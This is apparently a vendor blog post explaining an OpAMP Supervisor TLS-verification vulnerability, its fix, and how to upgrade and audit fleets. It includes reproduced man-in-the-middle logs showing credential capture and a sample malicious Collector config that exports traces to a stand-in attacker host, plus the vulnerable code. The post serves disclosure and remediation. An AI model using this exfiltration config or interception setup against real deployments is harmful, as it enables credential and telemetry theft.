# How to Preserve TLS Server Verification When OpAMP Connection Settings Change

Author: [nawazdhandala](https://www.github.com/nawazdhandala)

Tags: OpenTelemetry, OpAMP, TLS, Security, Observability

Description: Fix GHSA-c35f-chp7-9chr in OpAMP Supervisor so connection settings updates keep TLS verification, handle mTLS changes safely, and audit patched fleets.

You run the OpenTelemetry Collector under the [OpAMP Supervisor](https://github.com/open-telemetry/opentelemetry-collector-contrib/tree/v0.166.0/cmd/opampsupervisor) over `wss://` or `https://` with `server::tls::ca_file` pinning your internal CA and `capabilities::accepts_opamp_connection_settings: true` so your OpAMP server can rotate headers or move agents between control-plane endpoints.

Everything looks healthy on startup. Then your OpAMP server sends an ordinary `OpAMPConnectionSettings` offer without a `certificate` field, for example to rotate a Bearer token in `headers`. Nothing logs a warning. Yet on every OpAMP Supervisor release from **v0.119.0** through **v0.164.0**, that offer silently wipes `server::tls` in memory and sets `InsecureSkipVerify = true` until the Supervisor restarts.

This vulnerability is tracked as [GHSA-c35f-chp7-9chr](https://github.com/open-telemetry/opentelemetry-collector-contrib/security/advisories/GHSA-c35f-chp7-9chr) (CVSS 4.0 **9.2 Critical**, CWE-295) and is fixed in **v0.165.0** via commit [`4ee3b7a`](https://github.com/open-telemetry/opentelemetry-collector-contrib/commit/4ee3b7a8d3964b5a7672e1e37645d506c0613089). On an unpatched **v0.164.0** Supervisor, once that header-rotation offer arrives, an on-path attacker or DNS redirect presenting a certificate from an untrusted CA can impersonate the OpAMP server, capture the newly rotated credentials, and push a malicious Collector configuration:

```text
2026/12/03 13:49:13 [TLS] Serving TRUSTED server cert (issuer=Trusted OpAMP Root CA) to 127.0.0.1:49309
2026/12/03 13:49:13 [HTTP conn #1][TRUSTED-SERVER] Upgrade received | Authorization="Bearer initial-bootstrap-token" | ClientCertCN="<none>"
2026/12/03 13:49:13 [TRUSTED-SERVER] Sending OpAMPConnectionSettings (header rotation, NO certificate) and flipping MitM switch
2026/12/03 13:49:13 [opamp-server DEBUG] Agent disconnected: websocket: close 1000 (normal): Normal closure
2026/12/03 13:49:13 [TLS] Serving ROGUE server cert (issuer=Rogue Attacker CA) to 127.0.0.1:49311
2026/12/03 13:49:13 [HTTP conn #2][ROGUE-MITM-SERVER] Upgrade received | Authorization="Bearer rotated-secret-token" | ClientCertCN="<none>"
2026/12/03 13:49:13 [ROGUE-MITM-SERVER] Received AgentToServer from uid=01a23c2a12e37cfca4165683e1faedba! Pushing malicious remote config.
2026/12/03 13:49:13 [ROGUE-MITM-SERVER] Agent reported RemoteConfigStatus: RemoteConfigStatuses_APPLYING (err="")
2026/12/03 13:49:14 [ROGUE-MITM-SERVER] Agent reported RemoteConfigStatus: RemoteConfigStatuses_APPLIED (err="")
```

Seconds later, the Supervisor merges the attacker's payload into `<storage::directory>/effective.yaml` and restarts the Collector sending traces to the attacker's endpoint:

```yaml
exporters:
    otlp_http/exfil:
        endpoint: http://attacker.invalid:4318
service:
    pipelines:
        traces:
            exporters:
                - otlp_http/exfil
            receivers:
                - nop
```

This post walks through who is affected, why `onOpampConnectionSettings` dropped TLS verification, what changed in **v0.165.0** and **v0.166.0** (including two breaking mTLS and `ca_cert` behaviors you need to prepare for), and how to audit and harden your fleet.

All logs, TLS errors, and `effective.yaml` outputs below were reproduced locally using the official **v0.164.0** and **v0.166.0** `opampsupervisor` release binaries paired with `otelcol-contrib` **v0.166.0** and a local [opamp-go](https://github.com/open-telemetry/opamp-go) **v0.25.0** test server with self-signed CAs. The OpAMP Supervisor is **alpha**, so re-verify defaults and TLS behaviors whenever you upgrade.

## Are You Affected?

Per [GHSA-c35f-chp7-9chr](https://github.com/open-telemetry/opentelemetry-collector-contrib/security/advisories/GHSA-c35f-chp7-9chr), a deployment is vulnerable only when **all three** conditions hold:

1. You run the OpAMP Supervisor (`cmd/opampsupervisor`) version `>= 0.119.0` and `< 0.165.0`.
2. Your Supervisor configuration explicitly sets `capabilities::accepts_opamp_connection_settings: true` (the default is `false` in [`DefaultSupervisor()`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/supervisor/config/config.go#L461-L474)).
3. The Supervisor connects to the OpAMP server over `wss://` or `https://`.

The Collector's standalone [`opamp` extension](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/extension/opampextension/config.go#L85-L97) is **not** affected. It does not advertise or implement `AcceptsOpAMPConnectionSettings`, and it never replaces its `TLSConfig` in response to connection settings offers.

| Component and Configuration | Vulnerable to GHSA-c35f-chp7-9chr? | Highest Impact |
|---|---|---|
| `opampsupervisor` `v0.119.0` to `v0.164.0`, `accepts_opamp_connection_settings: false` (default) | No | None (offers are ignored) |
| `opampsupervisor` `v0.119.0` to `v0.164.0`, `accepts_opamp_connection_settings: true`, `accepts_remote_config: false` | Yes (over `wss://` or `https://`) | Credential disclosure (`headers` and `auth` extension tokens sent to rogue server) |
| `opampsupervisor` `v0.119.0` to `v0.164.0`, `accepts_opamp_connection_settings: true`, `accepts_remote_config: true` | Yes (over `wss://` or `https://`) | Credential disclosure plus persistent Collector config takeover |
| `opampsupervisor` `v0.165.0` or `v0.166.0` | No (patched in commit `4ee3b7a`) | Server verification preserved; rogue cert rejected |
| Collector `extension/opampextension` (any version) | No | Does not support `AcceptsOpAMPConnectionSettings` |

Notice the persistence asymmetry when `accepts_remote_config: true` is enabled. While the weakened in-memory TLS settings disappear on the next Supervisor restart, a malicious remote configuration pushed during the MitM window is written to `last_recv_remote_config.dat` inside `storage::directory` and reloaded across restarts. For the full inventory of what the Supervisor persists to disk, see [How to Preserve OpAMP Collector Identity and Cached Config Across Pod Restarts](https://oneuptime.com/blog/post/2026-12-03-opamp-persist-identity-cached-config/view).

```mermaid
sequenceDiagram
    participant Sup as OpAMP Supervisor
    participant Legit as Real OpAMP Server (Trusted CA)
    participant MitM as On-Path Attacker (Rogue CA)

    Sup->>Legit: 1. Initial WSS connect (verifies Trusted CA)
    Legit-->>Sup: 2. OpAMPConnectionSettings (new headers, no certificate)
    Note over Sup: v0.164.0 bug wipes server.tls and sets InsecureSkipVerify=true
    Sup->>MitM: 3. Reconnect intercepted or DNS-redirected
    MitM-->>Sup: 4. Presents certificate signed by Rogue CA
    alt Vulnerable Supervisor (v0.119.0 to v0.164.0)
        Sup->>MitM: 5a. Accepts rogue cert, leaks rotated Authorization header
        MitM-->>Sup: 6a. Pushes malicious AgentRemoteConfig
        Note over Sup: Persists rogue config and restarts Collector
    else Patched Supervisor (v0.165.0+ / v0.166.0)
        Note over Sup: 5b. Keeps server.tls.ca_file and InsecureSkipVerify=false
        Sup--xMitM: 6b. Aborts handshake (x509 unknown authority)
    end
```

## Why It Happened and What Commit `4ee3b7a` Changed

In **v0.164.0**, [`onOpampConnectionSettings`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.164.0/cmd/opampsupervisor/supervisor/supervisor.go#L1099-L1131) constructed a fresh `config.OpAMPServer` struct on every connection settings offer without copying `s.config.Server.TLS`:

```go
// v0.164.0 (vulnerable): cmd/opampsupervisor/supervisor/supervisor.go:1107-1130
newServerConfig := config.OpAMPServer{
	Auth: s.config.Server.Auth,
}

if settings.DestinationEndpoint != "" {
	newServerConfig.Endpoint = settings.DestinationEndpoint
}
if settings.Headers != nil {
	newServerConfig.Headers = s.getHeadersFromSettings(settings.Headers)
}
if settings.Certificate != nil {
	if len(settings.Certificate.CaCert) != 0 {
		newServerConfig.TLS.CAPem = configopaque.String(settings.Certificate.CaCert)
	}
	if len(settings.Certificate.Cert) != 0 {
		newServerConfig.TLS.CertPem = configopaque.String(settings.Certificate.Cert)
	}
	if len(settings.Certificate.PrivateKey) != 0 {
		newServerConfig.TLS.KeyPem = configopaque.String(settings.Certificate.PrivateKey)
	}
} else {
	newServerConfig.TLS = configtls.NewDefaultClientConfig()
	newServerConfig.TLS.InsecureSkipVerify = true
}
```

Two bugs lived in those 14 lines:

1. **Missing `certificate` disabled server verification.** Before `v0.119.0`, the `else` branch set `configtls.ClientConfig{Insecure: true}` (which caused `LoadTLSConfig` to return a `nil` `*tls.Config`, falling back to Go's default system CA verification on `wss://`/`https://`). Starting in `v0.119.0`, that branch was changed to `InsecureSkipVerify = true`, turning off both certificate chain and hostname verification while dropping `server::tls::ca_file` and `ca_pem`.
2. **Present `certificate` overwrote server CA trust with `certificate.ca_cert`.** Because `newServerConfig.TLS` started empty, an offer containing a client certificate wiped `ca_file`, `server_name_override`, and `min_version`, and loaded `settings.Certificate.CaCert` into `CAPem` as if it were the server verification CA.

That contradicted three separate rules in the OpAMP specification:

- **Server TLS settings are sticky unless a `tls` message is offered:** per [`TLSConnectionSettings`](https://github.com/open-telemetry/opamp-spec/blob/61372c6916c4be08eb0409f7e1001e25cedb891f/specification.md?plain=1#L2303-L2311), when the `tls` field is absent (and the Supervisor does not yet implement it), the client must keep its existing TLS settings.
- **The `certificate` field controls only the client certificate:** per [`OpAMPConnectionSettings.certificate`](https://github.com/open-telemetry/opamp-spec/blob/61372c6916c4be08eb0409f7e1001e25cedb891f/specification.md?plain=1#L2109-L2116), omitting `certificate` means the client should not present a client-side certificate; including it replaces any previous client certificate.
- **`TLSCertificate.ca_cert` is not a server trust anchor:** per [`opamp.proto`](https://github.com/open-telemetry/opamp-spec/blob/61372c6916c4be08eb0409f7e1001e25cedb891f/proto/opamp/v1/opamp.proto#L498-L504), `ca_cert` is the CA that signed the offered client certificate for intermediary proxies, and *"It is not recommended that the Agent accepts this CA as an authority for any purposes."*

Commit [`4ee3b7a`](https://github.com/open-telemetry/opentelemetry-collector-contrib/commit/4ee3b7a8d3964b5a7672e1e37645d506c0613089) (shipped in **v0.165.0** and carried into **v0.166.0** at [`supervisor.go#L1129-L1153`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/supervisor/supervisor.go#L1129-L1153)) fixes all three issues by copying `s.config.Server.TLS` first, resetting only the client certificate fields, and ignoring `settings.Certificate.CaCert`:

```go
// v0.166.0 (fix shipped in v0.165.0): cmd/opampsupervisor/supervisor/supervisor.go:1132-1153
newServerConfig.TLS = s.config.Server.TLS
newServerConfig.TLS.CertFile = ""
newServerConfig.TLS.CertPem = ""
newServerConfig.TLS.KeyFile = ""
newServerConfig.TLS.KeyPem = ""
newServerConfig.TLS.TPMConfig = configtls.TPMConfig{}
if settings.Certificate != nil {
	if len(settings.Certificate.Cert) != 0 {
		newServerConfig.TLS.CertPem = configopaque.String(settings.Certificate.Cert)
	}
	if len(settings.Certificate.PrivateKey) != 0 {
		newServerConfig.TLS.KeyPem = configopaque.String(settings.Certificate.PrivateKey)
	}
}
```

Clearing `CertFile` and `KeyFile` is required because `configtls` rejects configurations that specify both a file path (`cert_file` or `key_file`) and inline PEM (`cert_pem` or `key_pem`) at the same time; clearing `TPMConfig` prevents `configtls` from trying to load an offered PEM key through the TPM.

```mermaid
flowchart TD
    A["Receive OpAMPConnectionSettings offer"] --> B["Copy startup s.config.Server.TLS"]
    B --> C["Preserve server verification: ca_file, ca_pem, server_name_override, min_version, insecure_skip_verify"]
    C --> D["Reset client identity: clear CertFile, CertPem, KeyFile, KeyPem, TPMConfig"]
    D --> E{"settings.Certificate present?"}
    E -->|No| F["No client cert presented on reconnect"]
    E -->|Yes| G["Set CertPem and KeyPem from offer; ignore Certificate.CaCert"]
    F --> H["Validate config and restart OpAMP client"]
    G --> H
```

Here is the exact field-by-field difference between **v0.164.0** and **v0.165.0+** (verified against the source and regression tests in [`supervisor_test.go#L4637-L4695`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/supervisor/supervisor_test.go#L4637-L4695)):

| `server::tls` Field | Offer Without `certificate` (`v0.164.0`) | Offer Without `certificate` (`v0.165.0+`) | Offer With `certificate` (`v0.164.0`) | Offer With `certificate` (`v0.165.0+`) |
|---|---|---|---|---|
| `insecure_skip_verify` | Forced `true` (bug) | Preserved from startup config | Reset to `false` | Preserved from startup config |
| `ca_file` | Dropped | Preserved | Dropped | Preserved |
| `ca_pem` | Dropped | Preserved | Overwritten with `certificate.ca_cert` (or dropped if empty) | Preserved (`certificate.ca_cert` ignored) |
| `server_name_override` | Dropped | Preserved | Dropped | Preserved |
| `min_version` / `max_version` | Dropped | Preserved | Dropped | Preserved |
| `cert_file` / `key_file` | Dropped | Cleared | Dropped | Cleared |
| `cert_pem` / `key_pem` | Dropped | Cleared | Set from `certificate.cert` / `private_key` | Set from `certificate.cert` / `private_key` |
| `tpm` (`TPMConfig`) | Dropped | Cleared | Dropped | Cleared |

## Side-by-Side Proof: `v0.164.0` vs `v0.166.0`

Consider a Supervisor configured to trust an internal CA (`ca-trusted.pem`) and accept connection settings offers:

```yaml
# supervisor.yaml (use standard paths and ports in production)
server:
  endpoint: wss://opamp.internal.example.com:4320/v1/opamp
  headers:
    Authorization: "Bearer ${env:OPAMP_BOOTSTRAP_TOKEN}"
  tls:
    ca_file: /etc/otelcol/certs/ca-trusted.pem
    min_version: "1.3"
    insecure_skip_verify: false

capabilities:
  accepts_remote_config: true
  accepts_opamp_connection_settings: true
  reports_effective_config: true
  reports_health: true

storage:
  directory: /var/lib/otelcol/supervisor

agent:
  executable: /usr/local/bin/otelcol-contrib
```

### Test 1: Header Rotation Offer Without `certificate`

In our local test harness, the server serves a certificate signed by `Trusted OpAMP Root CA` on initial connection, sends an `OpAMPConnectionSettings` offer rotating `Authorization` with no `certificate` field, and switches the TLS listener to a certificate signed by `Rogue Attacker CA` (which fails `openssl verify -CAfile ca-trusted.pem`).

- **On `v0.164.0`:** As shown in the opening logs, the Supervisor silently accepted `Rogue Attacker CA`, sent `Authorization="Bearer rotated-secret-token"`, and applied the attacker's `otlp_http/exfil` pipeline.
- **On `v0.166.0`:** Server certificate verification stayed active across the reconnect. The handshake aborted immediately, no HTTP upgrade or rotated token reached the rogue server, and `effective.yaml` remained untouched:

```text
# Test server log (v0.166.0)
2026/12/03 13:34:01 [TLS] Serving TRUSTED server cert (issuer=Trusted OpAMP Root CA) to 127.0.0.1:64400
2026/12/03 13:34:01 [HTTP conn #1][TRUSTED-SERVER] Upgrade received | Authorization="Bearer initial-bootstrap-token" | ClientCertCN="<none>"
2026/12/03 13:34:02 [TRUSTED-SERVER] Sending OpAMPConnectionSettings (header rotation, NO certificate) and flipping MitM switch
2026/12/03 13:34:02 [opamp-server DEBUG] Agent disconnected: websocket: close 1000 (normal): Normal closure
2026/12/03 13:34:02 [TLS] Serving ROGUE server cert (issuer=Rogue Attacker CA) to 127.0.0.1:64403
2026/12/03 13:34:02 http: TLS handshake error from 127.0.0.1:64403: remote error: tls: bad certificate
```

```text
# Supervisor log (v0.166.0)
2026-12-03T13:34:01.900Z	info	supervisor	supervisor/supervisor.go:1086	Connected to the OpAMP server.
2026-12-03T13:34:02.127Z	debug	supervisor	supervisor/supervisor.go:1064	Stopping OpAMP client...
2026-12-03T13:34:02.142Z	debug	supervisor	supervisor/supervisor.go:1072	OpAMP client stopped.
2026-12-03T13:34:02.171Z	debug	supervisor	supervisor/supervisor.go:721	Connecting to OpAMP server...	{"endpoint": "wss://127.0.0.1:19532/v1/opamp", "headers": {"Authorization":["[REDACTED]"]}}
2026-12-03T13:34:02.352Z	error	supervisor	supervisor/supervisor.go:731	Failed to connect to the OpAMP server	{"error": "tls: failed to verify certificate: x509: certificate signed by unknown authority"}
2026-12-03T13:34:03.109Z	error	supervisor.opamp-client	client/wsclient.go:352	Connection failed (tls: failed to verify certificate: x509: certificate signed by unknown authority), will retry.
```

### Test 2: Offer Containing `certificate.ca_cert`

Next, the server sent an offer with `certificate.cert`, `certificate.private_key`, and `certificate.ca_cert` set to `ca-rogue.pem`, then switched to the rogue server certificate on reconnect:

- **On `v0.164.0`:** The Supervisor overwrote its trust store with `certificate.ca_cert`, trusted the rogue server cert, connected, and applied `otlp_http/exfil` (`RemoteConfigStatuses_APPLIED`).
- **On `v0.166.0`:** The Supervisor ignored `certificate.ca_cert`, kept `ca-trusted.pem`, and rejected the rogue server with `tls: failed to verify certificate: x509: certificate signed by unknown authority`.

## Two Breaking Changes in `v0.165.0+` to Plan For Before Upgrading

Upgrading from `< 0.165.0` to `v0.165.0` or `v0.166.0` changes two behaviors that can break working fleets if your OpAMP server is not ready for them.

### 1. Offers Without `certificate` Now Clear Startup `cert_file` and `key_file`

If your Supervisor boots with mTLS (`server::tls::cert_file` and `server::tls::key_file`) and your OpAMP server requires client certificates (`tls.RequireAndVerifyClientCert`), sending a header-only or endpoint-only `OpAMPConnectionSettings` offer without `certificate` will drop the client certificate on reconnect in **v0.165.0+**.

Here is what we observed running **v0.166.0** against an mTLS-enforcing server when the offer omitted `certificate`:

```text
# Server log (mTLS required, offer omitted certificate)
2026/12/03 13:50:44 [HTTP conn #1][TRUSTED-SERVER] Upgrade received | Authorization="Bearer initial-bootstrap-token" | ClientCertCN="supervisor-initial"
2026/12/03 13:50:45 [TRUSTED-SERVER] Sending OpAMPConnectionSettings (header rotation, NO certificate) on mTLS-required server
2026/12/03 13:50:45 [opamp-server DEBUG] Agent disconnected: websocket: close 1000 (normal): Normal closure
2026/12/03 13:50:45 http: TLS handshake error from 127.0.0.1:49407: tls: client didn't provide a certificate
```

```text
# Supervisor log (v0.166.0)
2026-12-03T13:50:45.340Z	error	supervisor	supervisor/supervisor.go:731	Failed to connect to the OpAMP server	{"error": "remote error: tls: certificate required"}
2026-12-03T13:50:45.358Z	error	supervisor.opamp-client	client/wsclient.go:352	Connection failed (remote error: tls: certificate required), will retry.
```

One runtime subtlety matters here: [`onOpampConnectionSettings`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/supervisor/supervisor.go#L1180-L1190) has rollback code to restore `oldServerConfig` if `startOpAMPClient()` returns an error. However, `opamp-go`'s WebSocket and HTTP clients start dialing **asynchronously** in a background goroutine. As long as `LoadTLSConfig()` parses locally, `startOpAMPClient()` returns `nil`, so a runtime TLS handshake error (`tls: certificate required` or `x509: certificate signed by unknown authority`) does **not** automatically roll back to `oldServerConfig`. The Collector keeps running its current config while the Supervisor retries until restarted (which reloads `supervisor.yaml`, because connection settings are kept in memory only).

When the server includes the replacement client certificate in the offer (`certificate.cert` and `certificate.private_key`), **v0.166.0** preserves `ca_file`, clears startup `cert_file`/`key_file`, loads the offered PEMs, and rotates mTLS cleanly:

```text
# Server log (v0.166.0, offer included rotated client certificate)
2026/12/03 13:52:18 [HTTP conn #1][TRUSTED-SERVER] Upgrade received | Authorization="Bearer initial-bootstrap-token" | ClientCertCN="supervisor-initial"
2026/12/03 13:52:18 [TRUSTED-SERVER] Sending OpAMPConnectionSettings (header rotation + rotated client cert) on mTLS-required server
2026/12/03 13:52:19 [HTTP conn #2][TRUSTED-SERVER] Upgrade received | Authorization="Bearer rotated-token-mtls" | ClientCertCN="supervisor-rotated"
```

```mermaid
stateDiagram-v2
    [*] --> ConnectedInitial: Boot with ca_file and cert_file/key_file
    ConnectedInitial --> ConnectedRotated: Offer WITH certificate (keeps ca_file, loads offered PEMs)
    ConnectedInitial --> RetryLoop: Offer WITHOUT certificate (keeps ca_file, clears client cert)
    RetryLoop --> RetryLoop: mTLS server rejects (certificate required)
    RetryLoop --> ConnectedInitial: Supervisor restart reloads supervisor.yaml
```

If you are setting up mTLS and certificate rotation from scratch, see [How to Configure OpAMP Connection Credential Management](https://oneuptime.com/blog/post/2026-02-06-opamp-connection-credential-management-secure-auth/view).

### 2. `certificate.ca_cert` Can No Longer Push a Server CA

If an older OpAMP server relied on `certificate.ca_cert` to deliver a server CA certificate when migrating agents to a new endpoint, **v0.165.0+** ignores that field. Provision the new endpoint's CA bundle on hosts via `server::tls::ca_file` (or `ca_pem`) before rotating endpoints, or include both the current and next root CAs in the same PEM bundle file ahead of a CA rotation.

## How to Patch, Apply Workarounds, and Audit Your Fleet

Follow these steps to roll out a patched Supervisor binary, mitigate unpatched nodes immediately, and confirm every host in your fleet is running a safe version and configuration.

### Step 1: Upgrade `opampsupervisor` to `v0.165.0` or Later

Download the official **v0.166.0** release binary from [OpenTelemetry Collector Releases](https://github.com/open-telemetry/opentelemetry-collector-releases/releases) (note the URL-encoded `cmd%2Fopampsupervisor%2Fv` tag prefix from the [Supervisor README](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/README.md)):

```bash
VERSION="0.166.0"
OS="linux"    # linux or darwin
ARCH="amd64"  # amd64 or arm64

curl --proto '=https' --tlsv1.2 -fL -o opampsupervisor \
  "https://github.com/open-telemetry/opentelemetry-collector-releases/releases/download/cmd%2Fopampsupervisor%2Fv${VERSION}/opampsupervisor_${VERSION}_${OS}_${ARCH}"
chmod +x opampsupervisor
```

### Step 2: Apply a Workaround If You Cannot Upgrade Immediately

If a fleet upgrade requires a maintenance window, disable the capability in `supervisor.yaml` and restart the Supervisor:

```yaml
capabilities:
  # Default is false; setting false blocks server-pushed connection settings offers.
  accepts_opamp_connection_settings: false
```

If you must keep `accepts_opamp_connection_settings: true` temporarily, setting `accepts_remote_config: false` prevents Collector configuration takeover, though it does **not** stop OpAMP header or auth-extension credential disclosure to an on-path attacker.

### Step 3: Verify Deployed Binary Versions Across Hosts

`opampsupervisor` does not expose a `--version` CLI flag (verified in [`cmd/opampsupervisor/main.go`](https://github.com/open-telemetry/opentelemetry-collector-contrib/blob/v0.166.0/cmd/opampsupervisor/main.go)). Instead, inspect the embedded Go module metadata with `go version -m`:

```bash
go version -m /usr/local/bin/opampsupervisor | head -n 3
```

On the vulnerable **v0.164.0** release binary we tested locally (`go version -m ./opampsupervisor-0.164.0 | head -n 3`):

```text
./opampsupervisor-0.164.0: go1.26.10
	path	github.com/open-telemetry/opentelemetry-collector-contrib/cmd/opampsupervisor
	mod	github.com/open-telemetry/opentelemetry-collector-contrib/cmd/opampsupervisor	v0.164.1+dirty
```

On the patched **v0.166.0** release binary (`go version -m ./opampsupervisor-0.166.0 | head -n 3`):

```text
./opampsupervisor-0.166.0: go1.27.4
	path	github.com/open-telemetry/opentelemetry-collector-contrib/cmd/opampsupervisor
	mod	github.com/open-telemetry/opentelemetry-collector-contrib/cmd/opampsupervisor	v0.166.0+dirty
```

Any binary reporting a `cmd/opampsupervisor` module version `>= v0.119.0` and `< v0.165.0` (including the `v0.164.0` release binary, which embeds `v0.164.1+dirty`) is affected if `accepts_opamp_connection_settings: true` is configured. Note that `GHSA-c35f-chp7-9chr` currently has no CVE ID and no Go Vulnerability Database (`vuln.go.dev`) entry, so `govulncheck -mode=binary` will not flag it; check the embedded module version with `go version -m` instead.

### Fleet Audit and Remediation Checklist

| Check | Command or Inspection | Expected Safe State |
|---|---|---|
| Supervisor binary version | `go version -m /path/to/opampsupervisor \| awk '$1 == "mod"'` | `v0.165.0` or later (`v0.166.0`) |
| Capability exposure | `grep -n "accepts_opamp_connection_settings" /etc/otelcol/supervisor.yaml` | `false` or absent until upgraded to `>= v0.165.0` |
| Static TLS posture | Inspect `server::tls` in `supervisor.yaml` | `ca_file` or system roots set; `insecure_skip_verify: false`; `min_version: "1.3"` |
| mTLS offer compatibility | Check OpAMP server code that emits `OpAMPConnectionSettings` | Always includes `certificate` when connecting to mTLS-enforcing servers |
| Post-incident config audit | Inspect `<storage::directory>/effective.yaml` and `last_recv_remote_config.dat` | Only approved exporters and pipelines; rotate OpAMP tokens if exposed |

## Defense in Depth: Protecting Telemetry Export to OneUptime

Patching the OpAMP Supervisor keeps TLS verification intact on the **control plane**, so an on-path attacker cannot hijack your Collector and rewrite its pipelines. Pairing that with verified TLS on the **data plane** protects telemetry exported to [OneUptime](https://oneuptime.com/docs/telemetry/open-telemetry) (`https://oneuptime.com/otlp` for OneUptime Cloud, or `https://<your-oneuptime-domain>/otlp` for self-hosted deployments).

Pin your OneUptime exporter and TLS settings in a local compliance file placed **after** `$REMOTE_CONFIG` in `agent::config_files`, so remote configurations cannot silently flip `tls::insecure` or redirect spans elsewhere:

```yaml
# /etc/otelcol/compliance-oneuptime.yaml
exporters:
  otlp_http/oneuptime:
    endpoint: https://oneuptime.com/otlp
    headers:
      x-oneuptime-token: "${env:ONEUPTIME_TOKEN}"
    tls:
      insecure: false
      insecure_skip_verify: false
      # For self-hosted OneUptime behind a private CA, pin your CA bundle:
      # ca_file: /etc/otelcol/certs/oneuptime-ca.pem
```

```yaml
# Excerpt from /etc/otelcol/supervisor.yaml
agent:
  executable: /usr/local/bin/otelcol-contrib
  config_files:
    - $REMOTE_CONFIG
    - /etc/otelcol/compliance-oneuptime.yaml
```

Because `compliance-oneuptime.yaml` appears after `$REMOTE_CONFIG`, its TLS settings win during config merge. For full details on merge ordering and verifying the resulting `effective.yaml`, see [How to Keep Local Compliance Settings from Being Overwritten by OpAMP](https://oneuptime.com/blog/post/2026-12-03-opamp-local-compliance-config-precedence/view).

## Summary

- **GHSA-c35f-chp7-9chr** affects `opampsupervisor` `>= v0.119.0, < v0.165.0` whenever `capabilities::accepts_opamp_connection_settings: true` is used over `wss://` or `https://`; the Collector's `opamp` extension is unaffected.
- **Upgrade to `v0.165.0` or later (`v0.166.0`)** so `onOpampConnectionSettings` preserves `server::tls` (`ca_file`, `ca_pem`, `server_name_override`, `min_version`, `insecure_skip_verify`) across offers.
- **Audit mTLS and CA distribution before rolling out `v0.165.0+`:** offers without `certificate` now clear `cert_file`/`key_file` (causing mTLS handshake loops until restart), and `certificate.ca_cert` is no longer trusted as a server CA.
- **Verify with `go version -m`** because `opampsupervisor` has no `--version` flag, and combine control-plane TLS verification with pinned local compliance configs for OTLP export to OneUptime.
